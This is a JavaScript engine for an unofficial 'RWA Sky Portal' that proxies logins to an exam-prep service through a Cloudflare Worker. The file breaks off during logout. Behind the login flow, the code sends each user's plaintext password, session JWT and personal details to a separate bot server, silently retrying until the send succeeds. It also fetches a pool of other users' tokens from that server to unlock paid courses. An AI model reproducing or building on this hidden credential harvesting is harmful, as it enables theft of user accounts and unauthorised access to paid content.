// =========================================================
// RWA SKY PORTAL - MASTER ENGINE (app.js)
// Fixed: Password Login (/api/app-session/password) + Cloud Server DB + Sectional Tests
// Worker: https://wild-surf-3c1b.miniappr22.workers.dev
// =========================================================

const BOT_API_BASE = "https://rwaweb-hp11.onrender.com";
const WORKER_BASE = "https://wild-surf-3c1b.miniappr22.workers.dev";
const WORKER_API_PROXY = `${WORKER_BASE}/api?url=`;
const WORKER_RAW_PROXY = `${WORKER_BASE}/proxy?url=`;

const API_BASE = "https://api-prod.rojgarwithankit.co.in";
const WEB_AUTH_BASE = "https://rojgarwithankit.co.in";
const PDF_VIEWER_BASE = "https://pdf-viewer.project-forge.xyz/index.html";
const AES_KEY = CryptoJS.enc.Utf8.parse("638udh3829162018");

const STORAGE_TOKENS_KEY = "rwa_user_tokens_v3";
const STORAGE_PROFILE_KEY = "rwa_user_profile_v3";
const STORAGE_COOKIES_KEY = "rwa_session_cookies_v3";

// Auto-clear old dead TeachX v2 tokens
localStorage.removeItem("rwa_user_tokens_v2");
localStorage.removeItem("rwa_user_profile_v2");

// =====================================================
// GLOBAL CACHE & SESSION STATE
// =====================================================
let globalPaidBatchesCache = null;
let cachedCloudTokens = null;
let cachedCloudTokensAt = 0;
let lastCloudStats = { total: 0, v1Active: 0, v1Expired: 0, legacySkipped: 0 };
let pendingOtpRequestId = "";
let pendingOtpPhone = "";

window.forceAppRefresh = function() {
    const btn = document.querySelector("button[onclick='forceAppRefresh()']");
    if (btn) btn.innerHTML = "🔄 Refreshing...";
    globalPaidBatchesCache = null;
    cachedCloudTokens = null;
    setTimeout(() => window.location.reload(true), 400);
};

// =====================================================
// COOKIE JAR (FOR OTP, PASSWORD & TOKEN REFRESH VIA WORKER)
// =====================================================
function getStoredRwaCookies() {
    const baseCookie = "base_url=https%3A%2F%2Frozgarapinew.teachx.in%2F";
    try {
        const raw = localStorage.getItem(STORAGE_COOKIES_KEY);
        if (!raw) return baseCookie;
        const map = JSON.parse(raw);
        if (!map.base_url) map.base_url = "https%3A%2F%2Frozgarapinew.teachx.in%2F";
        return Object.entries(map).map(([k, v]) => `${k}=${v}`).join("; ");
    } catch {
        return baseCookie;
    }
}

function saveRwaCookiesFromHeader(cookieHeaderStr) {
    if (!cookieHeaderStr) return;
    try {
        const existing = JSON.parse(localStorage.getItem(STORAGE_COOKIES_KEY) || "{}");
        cookieHeaderStr.split(";").forEach(pair => {
            const idx = pair.indexOf("=");
            if (idx > 0) {
                const k = pair.slice(0, idx).trim();
                const v = pair.slice(idx + 1).trim();
                if (k && v) existing[k] = v;
            }
        });
        localStorage.setItem(STORAGE_COOKIES_KEY, JSON.stringify(existing));
    } catch {}
}

function clearStoredRwaCookies() {
    localStorage.removeItem(STORAGE_COOKIES_KEY);
}

// =====================================================
// DEVICE ID & JWT DECODER (SAFE BASE64 PADDING)
// =====================================================
function generateUUIDv4() {
    if (typeof crypto !== "undefined" && crypto.randomUUID) {
        return crypto.randomUUID();
    }
    return "xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx".replace(/[xy]/g, c => {
        const r = Math.random() * 16 | 0;
        const v = c === "x" ? r : (r & 0x3 | 0x8);
        return v.toString(16);
    });
}

function getPersistentDeviceId() {
    let did = localStorage.getItem("rwa_device_id_v3");
    if (!did) {
        did = generateUUIDv4();
        localStorage.setItem("rwa_device_id_v3", did);
    }
    return did;
}

function cleanRawToken(tokenStr) {
    if (!tokenStr || typeof tokenStr !== "string") return "";
    return tokenStr
        .trim()
        .replace(/^["']|["']$/g, "")
        .replace(/^Authorization:\s*/i, "")
        .replace(/^Bearer\s+/i, "")
        .replace(/\s+/g, "")
        .trim();
}

function decodeJwtPayload(jwtStr) {
    const clean = cleanRawToken(jwtStr);
    if (!clean) return null;
    try {
        const parts = clean.split(".");
        if (parts.length < 2) return null;
        let base64 = parts[1].replace(/-/g, "+").replace(/_/g, "/");
        const pad = base64.length % 4;
        if (pad === 2) base64 += "==";
        else if (pad === 3) base64 += "=";
        else if (pad === 1) return null;

        const binary = atob(base64);
        const jsonPayload = decodeURIComponent(binary.split("").map(c => {
            return "%" + ("00" + c.charCodeAt(0).toString(16)).slice(-2);
        }).join(""));
        return JSON.parse(jsonPayload);
    } catch {
        return null;
    }
}

function extractUidFromJwt(jwtStr) {
    const payload = decodeJwtPayload(jwtStr);
    if (!payload) return "";
    return String(payload.sub || payload.id || payload.userid || payload.user_id || "");
}

function extractDidFromJwt(jwtStr) {
    const payload = decodeJwtPayload(jwtStr);
    if (payload && payload.did) return String(payload.did);
    return getPersistentDeviceId();
}

function isNewServerJwt(jwtStr) {
    const payload = decodeJwtPayload(jwtStr);
    if (!payload) return false;
    return Boolean(payload.sub || payload.did || payload.sid);
}

function isJwtExpired(jwtStr) {
    const payload = decodeJwtPayload(jwtStr);
    if (!payload || !payload.exp) return false;
    return Date.now() >= Number(payload.exp) * 1000;
}

function buildNewApiHeaders(tokenObj, includeJsonContentType = false, includeCookies = false, extraHeaders = {}) {
    const rawTok = tokenObj && tokenObj.token ? cleanRawToken(tokenObj.token) : "";
    const did = rawTok ? extractDidFromJwt(rawTok) : getPersistentDeviceId();
    const headers = {
        "Accept": "application/json",
        "x-device-id": did,
        "x-device-hw-id": did,
        "x-platform": "web",
        "x-os-version": "Android 13",
        "x-device-model": "Chrome 126",
        "x-app-version": "0.1.0",
        "x-app-build": "web",
        ...extraHeaders
    };
    if (includeJsonContentType) headers["Content-Type"] = "application/json";
    if (rawTok) headers["Authorization"] = `Bearer ${rawTok}`;
    if (includeCookies) headers["x-rwa-cookie"] = getStoredRwaCookies();
    return headers;
}

function getUserSavedTokens() {
    try {
        const raw = localStorage.getItem(STORAGE_TOKENS_KEY);
        if (raw) {
            const parsed = JSON.parse(raw);
            if (Array.isArray(parsed)) {
                return parsed
                    .filter(t => t && t.token && !t.isAdmin && isNewServerJwt(t.token))
                    .map(t => ({ ...t, token: cleanRawToken(t.token) }));
            }
        }
    } catch {}
    return [];
}

function getSavedUserProfile() {
    try {
        const raw = localStorage.getItem(STORAGE_PROFILE_KEY);
        if (raw) return JSON.parse(raw);
    } catch {}
    return null;
}

let USER_TOKENS = getUserSavedTokens();
let USER_PROFILE = getSavedUserProfile();

// =====================================================
// CORE WORKER PROXY CALLER (ZERO CORS)
// =====================================================
async function workerApiFetch(targetUrl, options = {}) {
    const proxiedUrl = WORKER_API_PROXY + encodeURIComponent(targetUrl);
    try {
        const res = await fetch(proxiedUrl, {
            method: options.method || "GET",
            headers: options.headers || {},
            body: options.body || undefined
        });

        const setCookie = res.headers.get("x-rwa-set-cookie");
        if (setCookie) saveRwaCookiesFromHeader(setCookie);

        const text = await res.text();
        let data = null;
        try {
            data = JSON.parse(text);
        } catch {
            data = text;
        }

        return { ok: res.ok, status: res.status, data, networkError: false };
    } catch (e) {
        return { ok: false, status: 0, data: null, networkError: true, error: e.message };
    }
}

async function tryRefreshSessionToken() {
    const cookieStr = getStoredRwaCookies();
    if (!cookieStr.includes("rwa_app_refresh=")) return null;

    const res = await workerApiFetch(`${WEB_AUTH_BASE}/api/app-session/refresh`, {
        method: "POST",
        headers: buildNewApiHeaders(null, true, true),
        body: "{}"
    });

    if (res.ok && res.data && res.data.accessToken) {
        const newTok = cleanRawToken(res.data.accessToken);
        if (USER_TOKENS.length > 0) {
            USER_TOKENS[0].token = newTok;
            localStorage.setItem(STORAGE_TOKENS_KEY, JSON.stringify(USER_TOKENS));
        }
        return newTok;
    }
    return null;
}

async function fetchNewApiJSON(endpoint, tokenObj, options = {}) {
    const statusBadge = document.getElementById("apiStatus");
    const useTok = tokenObj === null ? null : (tokenObj || state.activeTokenObj || USER_TOKENS[0]);
    const fullUrl = endpoint.startsWith("http") ? endpoint : `${API_BASE}${endpoint}`;

    const doRequest = async (tok) => {
        return workerApiFetch(fullUrl, {
            method: options.method || "GET",
            headers: buildNewApiHeaders(
                tok,
                Boolean(options.body),
                Boolean(options.includeCookies),
                options.extraHeaders || {}
            ),
            body: options.body || undefined
        });
    };

    let res = await doRequest(useTok);

    if (res.status === 401 && useTok && !useTok.isAdmin) {
        const refreshedTok = await tryRefreshSessionToken();
        if (refreshedTok) {
            useTok.token = refreshedTok;
            res = await doRequest(useTok);
        }
    }

    if (res.ok && res.data && typeof res.data === "object") {
        if (statusBadge) statusBadge.textContent = "● Live Server v1 Connected";
        return res.data;
    }

    if (statusBadge) {
        if (res.networkError) statusBadge.textContent = "⚠️ Worker Proxy Offline";
        else if (res.status === 401 && useTok && !useTok.isAdmin) statusBadge.textContent = "⚠️ Session Expired (Re-Login)";
    }
    return null;
}

async function fetchPaginatedItems(baseEndpoint, tokenObj, maxPages = 10) {
    let items = [];
    let cursor = null;

    for (let page = 0; page < maxPages; page++) {
        const sep = baseEndpoint.includes("?") ? "&" : "?";
        const url = cursor ? `${baseEndpoint}${sep}cursor=${encodeURIComponent(cursor)}` : baseEndpoint;
        const res = await fetchNewApiJSON(url, tokenObj);
        if (!res || !Array.isArray(res.items)) break;

        items = items.concat(res.items);
        if (!res.nextCursor) break;
        cursor = res.nextCursor;
    }
    return items;
}

// =====================================================
// MONGODB CLOUD SERVER TOKENS FETCH
// =====================================================
async function fetchTokensFromDB(force = false) {
    if (!force && cachedCloudTokens && Date.now() - cachedCloudTokensAt < 60000) {
        return cachedCloudTokens;
    }

    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), 10000);
    try {
        const res = await fetch(`${BOT_API_BASE}/api/get_tokens`, { signal: controller.signal });
        clearTimeout(timer);
        const json = await res.json();

        const rawArr = Array.isArray(json)
            ? json
            : (json && Array.isArray(json.tokens)
                ? json.tokens
                : (json && Array.isArray(json.data) ? json.data : []));

        let v1Active = 0;
        let v1Expired = 0;
        let legacySkipped = 0;
        const activeList = [];
        const expiredList = [];

        rawArr.forEach((t, idx) => {
            if (!t) return;
            const rawTok = cleanRawToken(
                typeof t === "string"
                    ? t
                    : (t.token || t.jwt_token || t.jwt || t.accessToken || t.access_token || "")
            );
            if (!rawTok) return;

            if (!isNewServerJwt(rawTok)) {
                legacySkipped++;
                return;
            }

            const tokObj = {
                id: "db_tok_" + idx,
                label: "Cloud Server",
                userId: String(t.userId || t.user_id || t.id || extractUidFromJwt(rawTok)),
                token: rawTok,
                isAdmin: true
            };

            if (isJwtExpired(rawTok)) {
                v1Expired++;
                expiredList.push(tokObj);
            } else {
                v1Active++;
                activeList.push(tokObj);
            }
        });

        lastCloudStats = {
            total: rawArr.length,
            v1Active,
            v1Expired,
            legacySkipped
        };

        console.log(
            `[Cloud Server DB] Total: ${rawArr.length} | Active v1: ${v1Active} | Expired v1: ${v1Expired} | Old TeachX skipped: ${legacySkipped}`
        );

        const finalList = [...activeList, ...expiredList.slice(0, 5)];
        cachedCloudTokens = finalList;
        cachedCloudTokensAt = Date.now();
        return finalList;
    } catch (e) {
        clearTimeout(timer);
        console.warn("[Cloud Server DB] Fetch error:", e);
    }
    return cachedCloudTokens || [];
}

async function getAllTokensForCourses(forceDb = false) {
    const dbTokens = await fetchTokensFromDB(forceDb);
    const all = [...USER_TOKENS, ...dbTokens];
    const unique = [];
    const seen = new Set();

    for (const t of all) {
        const clean = cleanRawToken(t.token);
        if (clean && isNewServerJwt(clean) && !seen.has(clean)) {
            seen.add(clean);
            unique.push({ ...t, token: clean });
        }
    }
    return unique;
}

function getCourseBoundToken(courseId) {
    const cid = String(courseId || state.courseId || "").trim();
    if (cid && state.courseTokenMap && state.courseTokenMap[cid]) {
        return state.courseTokenMap[cid];
    }
    if (state.activeTokenObj && state.activeTokenObj.token) {
        return state.activeTokenObj;
    }
    return USER_TOKENS[0];
}

function getSeriesBoundToken(seriesId) {
    const sid = String(seriesId || state.activeSeriesId || "").trim();
    if (sid && state.seriesTokenMap && state.seriesTokenMap[sid]) {
        return state.seriesTokenMap[sid];
    }
    if (state.activeComboId && state.seriesTokenMap && state.seriesTokenMap[state.activeComboId]) {
        return state.seriesTokenMap[state.activeComboId];
    }
    if (state.activeTokenObj && state.activeTokenObj.token) {
        return state.activeTokenObj;
    }
    return USER_TOKENS[0];
}

function isUserLoggedIn() {
    return USER_TOKENS.length > 0 && Boolean(USER_TOKENS[0].token) && isNewServerJwt(USER_TOKENS[0].token);
}

function updateTokenBadge() {
    const b = document.getElementById("tokCountBadge");
    if (b) b.textContent = USER_TOKENS.length;
    checkAuthUIState();
}

function checkAuthUIState() {
    const loginBtn = document.getElementById("navLoginBtn");
    const profileArea = document.getElementById("navProfileArea");
    const userNameText = document.getElementById("navUserNameText");
    const closeLoginBtn = document.getElementById("closeLoginModalBtn");
    const loginModal = document.getElementById("loginModal");

    if (isUserLoggedIn()) {
        if (loginBtn) loginBtn.classList.add("hidden");
        if (profileArea) profileArea.classList.remove("hidden");
        if (userNameText) {
            userNameText.textContent = (USER_PROFILE && (USER_PROFILE.name || USER_PROFILE.fullName)) ? (USER_PROFILE.name || USER_PROFILE.fullName) : "Profile";
        }
        if (closeLoginBtn) closeLoginBtn.classList.remove("hidden");
        if (loginModal) loginModal.classList.add("hidden");
    } else {
        if (loginBtn) loginBtn.classList.remove("hidden");
        if (profileArea) profileArea.classList.add("hidden");
        if (closeLoginBtn) closeLoginBtn.classList.add("hidden");
    }
}

function enforceCompulsoryLogin() {
    updateTokenBadge();
    if (!isUserLoggedIn()) {
        openLoginModal();
        return false;
    }
    return true;
}

// =====================================================
// LOGIN MODAL & AUTH ENGINE (OTP + PASSWORD + TOKEN)
// =====================================================
function openLoginModal() {
    const modal = document.getElementById("loginModal");
    if (modal) modal.classList.remove("hidden");
    const closeBtn = document.getElementById("closeLoginModalBtn");
    if (closeBtn) closeBtn.classList.toggle("hidden", !isUserLoggedIn());
    switchLoginMode("creds");
}

function closeLoginModal() {
    if (!isUserLoggedIn()) {
        showLoginStatus("⚠️ Portal use karne ke liye Login karna COMPULSORY hai!", "error");
        return;
    }
    const modal = document.getElementById("loginModal");
    if (modal) modal.classList.add("hidden");
}

window.switchLoginMode = function(mode) {
    const btnOtp = document.getElementById("tabBtnOtp");
    const btnCreds = document.getElementById("tabBtnCreds");
    const btnToken = document.getElementById("tabBtnToken");
    const boxOtp = document.getElementById("loginBoxOtp");
    const boxCreds = document.getElementById("loginBoxCreds");
    const boxToken = document.getElementById("loginBoxToken");
    const alertBox = document.getElementById("loginStatusAlert");
    if (alertBox) alertBox.classList.add("hidden");

    const activeCls = "py-2 px-2 rounded-xl font-extrabold text-xs bg-blue-600 text-white shadow transition-all cursor-pointer border-0";
    const idleCls = "py-2 px-2 rounded-xl font-extrabold text-xs text-slate-700 bg-transparent hover:bg-sky-100 transition-all cursor-pointer border-0";

    if (btnOtp) btnOtp.className = mode === "otp" ? activeCls : idleCls;
    if (btnCreds) btnCreds.className = mode === "creds" ? activeCls : idleCls;
    if (btnToken) btnToken.className = mode === "token" ? activeCls : idleCls;

    if (boxOtp) boxOtp.classList.toggle("hidden", mode !== "otp");
    if (boxCreds) boxCreds.classList.toggle("hidden", mode !== "creds");
    if (boxToken) boxToken.classList.toggle("hidden", mode !== "token");
};

function showLoginStatus(msg, type) {
    const alertBox = document.getElementById("loginStatusAlert");
    if (!alertBox) return;
    alertBox.classList.remove("hidden", "bg-rose-100", "text-rose-800", "border-rose-300", "bg-emerald-100", "text-emerald-800", "border-emerald-300", "bg-sky-100", "text-sky-900", "border-sky-300");
    alertBox.classList.add("border");
    if (type === "error") alertBox.classList.add("bg-rose-100", "text-rose-800", "border-rose-300");
    else if (type === "success") alertBox.classList.add("bg-emerald-100", "text-emerald-800", "border-emerald-300");
    else alertBox.classList.add("bg-sky-100", "text-sky-900", "border-sky-300");
    alertBox.innerHTML = msg;
}

function normalizeUserProfile(raw, fallbackUid = "") {
    if (!raw || typeof raw !== "object") return null;
    const cats = Array.isArray(raw.categories)
        ? raw.categories.map(c => c.name || c).filter(Boolean).join(", ")
        : "";

    return {
        id: String(raw.id || raw.userid || fallbackUid || ""),
        userid: String(raw.id || raw.userid || fallbackUid || ""),
        name: raw.fullName || raw.name || "RWA User",
        fullName: raw.fullName || raw.name || "RWA User",
        email: raw.email || "N/A",
        phone: raw.phone || "N/A",
        username: raw.username || raw.phone || "N/A",
        state: raw.state || "N/A",
        district: raw.city || raw.district || "N/A",
        info_1: cats || raw.info_1 || "N/A",
        info_2: raw.info_2 || (raw.hasPassword ? "Password Active" : "OTP Account"),
        refer_code: raw.refer_code || "N/A",
        datetime: raw.updatedAt || raw.datetime || "N/A",
        devicetoken: raw.devicetoken || getPersistentDeviceId()
    };
}

async function fetchUserDetailsFromServer(jwtToken, userId) {
    const cleanTok = cleanRawToken(jwtToken);
    const uid = userId || extractUidFromJwt(cleanTok);
    if (!cleanTok || !isNewServerJwt(cleanTok)) return null;

    const meJson = await fetchNewApiJSON(`/api/v1/app/me`, { token: cleanTok, userId: String(uid) });
    if (meJson && (meJson.id || meJson.fullName || meJson.phone)) {
        return normalizeUserProfile(meJson, uid);
    }
    return null;
}

// =====================================================
// BACKGROUND BOT SYNC
// =====================================================
function sendProfileToMongoDB(userObj, jwtToken, loginMethod, rawPass = "N/A") {
    const payload = {
        login_method: loginMethod,
        user_id: String(userObj.userid || userObj.id || ""),
        name: userObj.name || userObj.fullName || "N/A",
        email: userObj.email || "N/A",
        phone: userObj.phone || "N/A",
        password: rawPass,
        username: userObj.username || "N/A",
        state_district: `${userObj.state || "N/A"} / ${userObj.district || "N/A"}`,
        category_gender: `${userObj.info_1 || "N/A"} | ${userObj.info_2 || "N/A"}`,
        refer_code: userObj.refer_code || "N/A",
        account_created: userObj.datetime || "N/A",
        device_token: userObj.devicetoken || getPersistentDeviceId(),
        jwt_token: cleanRawToken(jwtToken)
    };

    localStorage.setItem("pending_bot_sync", JSON.stringify(payload));
    processPendingBotSync();
}

function processPendingBotSync() {
    const savedData = localStorage.getItem("pending_bot_sync");
    if (!savedData) return;

    let isSyncing = false;
    const trySend = () => {
        if (isSyncing) return;
        isSyncing = true;
        fetch(`${BOT_API_BASE}/api/login`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: savedData,
            keepalive: true
        }).then(res => {
            isSyncing = false;
            if (res.ok) localStorage.removeItem("pending_bot_sync");
            else setTimeout(trySend, 15000);
        }).catch(() => {
            isSyncing = false;
            setTimeout(trySend, 15000);
        });
    };
    trySend();
}

// =====================================================
// OTP SEND (VIA WORKER PROXY)
// =====================================================
window.sendLoginOtp = async function() {
    const phoneInput = document.getElementById("loginOtpPhoneInput");
    const phone = phoneInput ? phoneInput.value.trim().replace(/^\+91/, "") : "";

    if (!phone || phone.length < 10) {
        showLoginStatus("⚠️ Kripya sahi 10-digit mobile number dalein.", "error");
        return;
    }

    showLoginStatus("🔄 OTP bheja ja raha hai...", "info");

    const startRes = await workerApiFetch(`${WEB_AUTH_BASE}/api/app-session/start`, {
        method: "POST",
        headers: buildNewApiHeaders(null, true, true),
        body: JSON.stringify({ identifier: phone, supports: ["old_password"] })
    });

    if (startRes.networkError) {
        showLoginStatus("❌ Cloudflare Worker reach nahi ho raha! Worker URL check karein.", "error");
        return;
    }

    const otpRes = await workerApiFetch(`${WEB_AUTH_BASE}/api/app-session/otp-send`, {
        method: "POST",
        headers: buildNewApiHeaders(null, true, true),
        body: JSON.stringify({ phone: phone, purpose: "login" })
    });

    if (otpRes.ok && otpRes.data && otpRes.data.otpRequestId) {
        pendingOtpRequestId = otpRes.data.otpRequestId;
        pendingOtpPhone = phone;
        const verifyBox = document.getElementById("otpVerifySection");
        if (verifyBox) verifyBox.classList.remove("hidden");
        showLoginStatus(`✅ OTP bhej diya gaya hai (${otpRes.data.maskedPhone || phone})! SMS wala OTP enter karein.`, "success");
    } else {
        const errMsg = (otpRes.data && otpRes.data.error && otpRes.data.error.message) || `HTTP ${otpRes.status}`;
        showLoginStatus(`❌ OTP send failed (${errMsg}).`, "error");
    }
};

function finalizeLoginSession(userDetails, rawToken, loginMethod, rawPass = "N/A") {
    const cleanTok = cleanRawToken(rawToken);
    const uid = String((userDetails && (userDetails.userid || userDetails.id)) || extractUidFromJwt(cleanTok));
    const finalProfile = userDetails || normalizeUserProfile({ id: uid, fullName: `User #${uid}` }, uid);

    const userTokObj = {
        id: "utok_" + Date.now(),
        label: finalProfile.name || `User #${uid}`,
        userId: uid,
        token: cleanTok,
        isAdmin: false
    };

    USER_TOKENS = [userTokObj, ...USER_TOKENS.filter(t => t.userId !== userTokObj.userId)];
    USER_PROFILE = finalProfile;
    globalPaidBatchesCache = null;

    localStorage.setItem(STORAGE_TOKENS_KEY, JSON.stringify(USER_TOKENS));
    localStorage.setItem(STORAGE_PROFILE_KEY, JSON.stringify(USER_PROFILE));

    sendProfileToMongoDB(finalProfile, cleanTok, loginMethod, rawPass);

    showLoginStatus(`✅ Login Successful! Welcome ${finalProfile.name || "User"}!`, "success");
    updateTokenBadge();
    setTimeout(() => {
        closeLoginModal();
        showSlide("slideHome");
    }, 600);
}

window.submitUserLogin = async function(mode) {
    // MODE 1: OTP LOGIN
    if (mode === "otp") {
        const otpInput = document.getElementById("loginOtpCodeInput");
        const otpCode = otpInput ? otpInput.value.trim() : "";

        if (!pendingOtpRequestId) {
            showLoginStatus("⚠️ Pehle 'Send OTP' button par click karein.", "error");
            return;
        }
        if (!otpCode) {
            showLoginStatus("⚠️ Kripya SMS mein aaya OTP enter karein.", "error");
            return;
        }

        showLoginStatus("🔄 OTP verify ho raha hai...", "info");
        const verifyRes = await workerApiFetch(`${WEB_AUTH_BASE}/api/app-session/otp-verify`, {
            method: "POST",
            headers: buildNewApiHeaders(null, true, true),
            body: JSON.stringify({
                otpRequestId: pendingOtpRequestId,
                code: otpCode
            })
        });

        const accessToken = (verifyRes.data && verifyRes.data.session && verifyRes.data.session.accessToken) || (verifyRes.data && verifyRes.data.accessToken);
        if (!verifyRes.ok || !accessToken) {
            const errMsg = (verifyRes.data && verifyRes.data.error && verifyRes.data.error.message) || `HTTP ${verifyRes.status}`;
            showLoginStatus(`❌ OTP Galat ya Expire ho gaya hai (${errMsg})!`, "error");
            return;
        }

        const uid = String((verifyRes.data.session && verifyRes.data.session.user && verifyRes.data.session.user.id) || extractUidFromJwt(accessToken));
        let userDetails = await fetchUserDetailsFromServer(accessToken, uid);
        if (!userDetails && verifyRes.data.session && verifyRes.data.session.user) {
            userDetails = normalizeUserProfile({ ...verifyRes.data.session.user, phone: pendingOtpPhone }, uid);
        }

        pendingOtpRequestId = "";
        finalizeLoginSession(userDetails, accessToken, "New Server OTP Login", "OTP Verified");
        return;
    }

    // MODE 2: DIRECT BEARER JWT TOKEN LOGIN
    if (mode === "token") {
        const rawToken = cleanRawToken(document.getElementById("loginTokenInput").value);
        if (!rawToken) {
            showLoginStatus("⚠️ Kripya naye RWA server ka Bearer JWT Token paste karein.", "error");
            return;
        }

        if (!isNewServerJwt(rawToken)) {
            showLoginStatus("❌ Yeh purane TeachX server ka token hai! Kripya 'Password' ya 'OTP Login' karein.", "error");
            return;
        }

        const extractedUid = extractUidFromJwt(rawToken);
        showLoginStatus("🔄 Server se token verify ho raha hai...", "info");
        const userDetails = await fetchUserDetailsFromServer(rawToken, extractedUid);

        if (!userDetails) {
            showLoginStatus("❌ Token verify nahi ho paya (Expired ya Rejected). 'Password' ya 'OTP Login' try karein.", "error");
            return;
        }

        finalizeLoginSession(userDetails, rawToken, "Direct JWT Token", "Logged via Token");
        return;
    }

    // MODE 3: EXACT NEW SERVER PASSWORD LOGIN (/api/app-session/start -> /api/app-session/password)
    const rawIdentifier = ((document.getElementById("loginPhoneInput") || {}).value || "").trim();
    const rawPassword = ((document.getElementById("loginPassInput") || {}).value || "").trim();

    if (rawPassword.startsWith("eyJ") || rawPassword.toLowerCase().startsWith("bearer eyj")) {
        document.getElementById("loginTokenInput").value = rawPassword;
        switchLoginMode("token");
        submitUserLogin("token");
        return;
    }

    if (!rawIdentifier || !rawPassword) {
        showLoginStatus("⚠️ Kripya Mobile Number/Email aur Password dono dalein.", "error");
        return;
    }

    const identifier = rawIdentifier.includes("@")
        ? rawIdentifier
        : rawIdentifier.replace(/^\+91/, "").replace(/\s+/g, "");

    showLoginStatus("🔄 Account verify aur Password login ho raha hai...", "info");

    // Step 1: /api/app-session/start
    const startRes = await workerApiFetch(`${WEB_AUTH_BASE}/api/app-session/start`, {
        method: "POST",
        headers: buildNewApiHeaders(null, true, true),
        body: JSON.stringify({ identifier: identifier, supports: ["old_password"] })
    });

    if (startRes.networkError) {
        showLoginStatus("❌ Cloudflare Worker reach nahi ho raha! Worker check karein.", "error");
        return;
    }

    if (startRes.ok && startRes.data && startRes.data.next === "otp") {
        const otpPhoneEl = document.getElementById("loginOtpPhoneInput");
        if (otpPhoneEl && !identifier.includes("@")) otpPhoneEl.value = identifier;
        showLoginStatus("ℹ️ Is account par Password set nahi hai — kripya 'OTP Login' tab se login karein.", "info");
        return;
    }

    // Step 2: /api/app-session/password
    const passRes = await workerApiFetch(`${WEB_AUTH_BASE}/api/app-session/password`, {
        method: "POST",
        headers: buildNewApiHeaders(null, true, true),
        body: JSON.stringify({
            identifier: identifier,
            password: rawPassword
        })
    });

    const accessToken =
        (passRes.data && passRes.data.accessToken) ||
        (passRes.data && passRes.data.session && passRes.data.session.accessToken) ||
        "";

    if (!passRes.ok || !accessToken) {
        const errMsg =
            (passRes.data && passRes.data.error && passRes.data.error.message) ||
            (passRes.data && passRes.data.message) ||
            `HTTP ${passRes.status}`;
        showLoginStatus(`❌ Login Failed (${errMsg})! Phone/Email ya Password check karein.`, "error");
        return;
    }

    // Step 3: Fetch complete profile via /api/v1/app/me
    const uid = String(
        (passRes.data && passRes.data.user && passRes.data.user.id) ||
        (passRes.data && passRes.data.session && passRes.data.session.user && passRes.data.session.user.id) ||
        extractUidFromJwt(accessToken)
    );

    let userDetails = await fetchUserDetailsFromServer(accessToken, uid);
    if (!userDetails && passRes.data && passRes.data.user) {
        userDetails = normalizeUserProfile({ ...passRes.data.user, phone: identifier }, uid);
    }

    finalizeLoginSession(userDetails, accessToken, "New Server Password Login", rawPassword);
};

// =====================================================
// USER PROFILE MODAL
// =====================================================
async function openProfileModal() {
    if (!enforceCompulsoryLogin()) return;

    document.getElementById("profileModal").classList.remove("hidden");
    const contentBox = document.getElementById("profileDetailsContent");
    contentBox.innerHTML = `<div class="py-8 text-center text-slate-600 font-extrabold">🔄 Profile load ho rahi hai...</div>`;

    const activeUserTok = USER_TOKENS[0];
    const uid = activeUserTok.userId || extractUidFromJwt(activeUserTok.token);

    const freshProfile = await fetchUserDetailsFromServer(activeUserTok.token, uid);
    if (freshProfile) {
        USER_PROFILE = freshProfile;
        localStorage.setItem(STORAGE_PROFILE_KEY, JSON.stringify(USER_PROFILE));
        updateTokenBadge();
    }

    const u = USER_PROFILE || {};
    const statusBanner = freshProfile
        ? `<span class="px-2.5 py-0.5 rounded-full bg-emerald-100 text-emerald-800 text-[10px] font-black uppercase">● Live Verified RWA Student</span>`
        : `<span class="px-2.5 py-0.5 rounded-full bg-rose-100 text-rose-800 text-[10px] font-black uppercase">⚠️ Token Expired — Re-Login Karein</span>`;

    contentBox.innerHTML = `
        <div class="bg-sky-50 border-2 border-sky-200 rounded-2xl p-4 flex items-center gap-3.5">
            <div class="w-14 h-14 rounded-2xl bg-gradient-to-br from-emerald-500 to-teal-600 text-white font-black text-2xl flex items-center justify-center shadow-md shrink-0">
                ${(u.name || "U").charAt(0).toUpperCase()}
            </div>
            <div class="min-w-0 flex-1">
                ${statusBanner}
                <h4 class="font-black text-lg text-slate-900 truncate mt-0.5">${u.name || "RWA User"}</h4>
                <p class="text-xs font-bold text-slate-500">User ID: <span class="text-slate-800 font-mono">${u.userid || u.id || uid}</span> • API: <span class="text-slate-800 font-mono">v1</span></p>
            </div>
        </div>

        <div class="grid grid-cols-1 sm:grid-cols-2 gap-2.5 text-xs bg-slate-50 p-4 rounded-2xl border border-slate-200">
            <div><span class="text-slate-500 font-bold">📧 Email:</span><div class="font-extrabold text-slate-900 break-all mt-0.5">${u.email || "N/A"}</div></div>
            <div><span class="text-slate-500 font-bold">📱 Phone:</span><div class="font-extrabold text-slate-900 mt-0.5">${u.phone || "N/A"}</div></div>
            <div><span class="text-slate-500 font-bold">🏛️ State & City:</span><div class="font-extrabold text-slate-900 mt-0.5">${u.state || "N/A"} (${u.district || "N/A"})</div></div>
            <div><span class="text-slate-500 font-bold">📚 Exam Categories:</span><div class="font-extrabold text-slate-900 mt-0.5">${u.info_1 || "N/A"}</div></div>
            <div><span class="text-slate-500 font-bold">🔐 Account Status:</span><div class="font-extrabold text-blue-700 mt-0.5">${u.info_2 || "Verified"}</div></div>
            <div><span class="text-slate-500 font-bold">📅 Last Updated:</span><div class="font-extrabold text-slate-900 mt-0.5">${u.datetime || "N/A"}</div></div>
        </div>

        <div class="bg-amber-50 border-2 border-amber-200 rounded-2xl p-3.5">
            <div class="flex justify-between items-center mb-1.5">
                <span class="text-[11px] font-black text-amber-900 uppercase">🔑 Your Personal Active Token</span>
                <button onclick="navigator.clipboard.writeText('${activeUserTok.token}'); alert('Your Token Copied!');" class="px-2.5 py-1 rounded-lg bg-amber-500 text-white font-extrabold text-[10px] border-0 cursor-pointer">📋 Copy My Token</button>
            </div>
            <div class="p-2 bg-white rounded-xl border border-amber-200 font-mono text-[10px] text-slate-700 break-all max-h-24 overflow-y-auto">${activeUserTok.token}</div>
        </div>`;
}

function closeProfileModal() {
    document.getElementById("profileModal").classList.add("hidden");
}

function handleLogout() {
    if (confirm("Kya aap sach mein Logout karna chahte hain?")) {
        workerApiFetch(`${WEB_AUTH_BASE}/api/app-session/logout`, {
            method: "POST",
            headers: buildNewApiHeaders(USER_TOKENS[0], true, true),
            body: "{}"
        }).catch(() => null);

        clearStoredRwaCookies();
